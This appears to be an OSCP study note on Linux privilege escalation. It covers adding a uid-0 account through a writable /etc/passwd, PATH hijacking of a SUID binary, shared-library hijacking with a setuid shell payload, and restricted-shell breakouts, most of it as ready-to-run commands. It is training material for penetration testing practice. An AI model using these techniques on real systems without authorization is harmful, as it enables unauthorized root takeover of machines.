---
title: Writable files, PATH, and shell breakouts
description: Escalate via a writable /etc/passwd, PATH hijacking of relative commands,
  writable service/library paths, and restricted-shell (rbash) breakouts.
tags:
  - oscp
  - techniques
  - linux
  - privilege-escalation
  - path-hijack
  - rbash
---

# Writable files, PATH, and shell breakouts

[[OSCP/04-Linux-Escalation/README|Phase guide]] · [[OSCP/04-Linux-Escalation/Linux-Privilege-Escalation|Privesc overview]]

When a privileged process trusts a file or lookup you control, redirect it. Confirm write access and a privileged consumer before acting.

## Writable /etc/passwd

If `/etc/passwd` is writable, add a root-equivalent account with a known password:

```bash
openssl passwd Password123                                            # generate a DES/MD5 hash
echo 'root2:<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd           # uid 0 account
su root2                                                              # become root
```

## PATH hijacking

If a privileged binary (SUID or a root cron/script) calls another program by **relative name**, place a malicious one earlier in `PATH`:

```bash
strings /path/to/suid_binary                 # spot a relative call like system("service ...")
echo -e '#!/bin/bash\n/bin/bash -p' > /tmp/service && chmod +x /tmp/service
export PATH=/tmp:$PATH                        # your binary resolves first
/path/to/suid_binary                          # runs /tmp/service as the owner
```

## Writable library path

A binary that loads a library from a writable or relative directory can be hijacked (also see [[OSCP/04-Linux-Escalation/Sudo-Abuse#LD_LIBRARY_PATH injection|LD_LIBRARY_PATH]] and [[OSCP/04-Linux-Escalation/SUID-SGID#Shared-library hijack of a SUID binary|SUID library hijack]]):

```bash
ldd /path/to/binary                                           # find a writable/relative .so
gcc -shared -fPIC -nostartfiles -o /writable/lib.so evil.c    # void _init(){setuid(0);system("/bin/bash -i");}
```

## Restricted shell (rbash) breakout

```bash
export PATH=$PATH:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin   # restore PATH if trimmed
vi -c ':!/bin/sh' /dev/null                   # break out via editor
less /etc/profile                             # then type: !/bin/sh
ssh <user>@<rhost> -t sh                       # request a non-restricted shell on login
```

## Common writable staging directories

`/tmp`, `/dev/shm`, and any directory from `find / -writable -type d` are where you drop payloads, compiled `.so`/exe, and scripts. A writable directory is only useful once you name the privileged process that reads it. Prove root with `id` and clean up planted files and `/etc/passwd` edits.
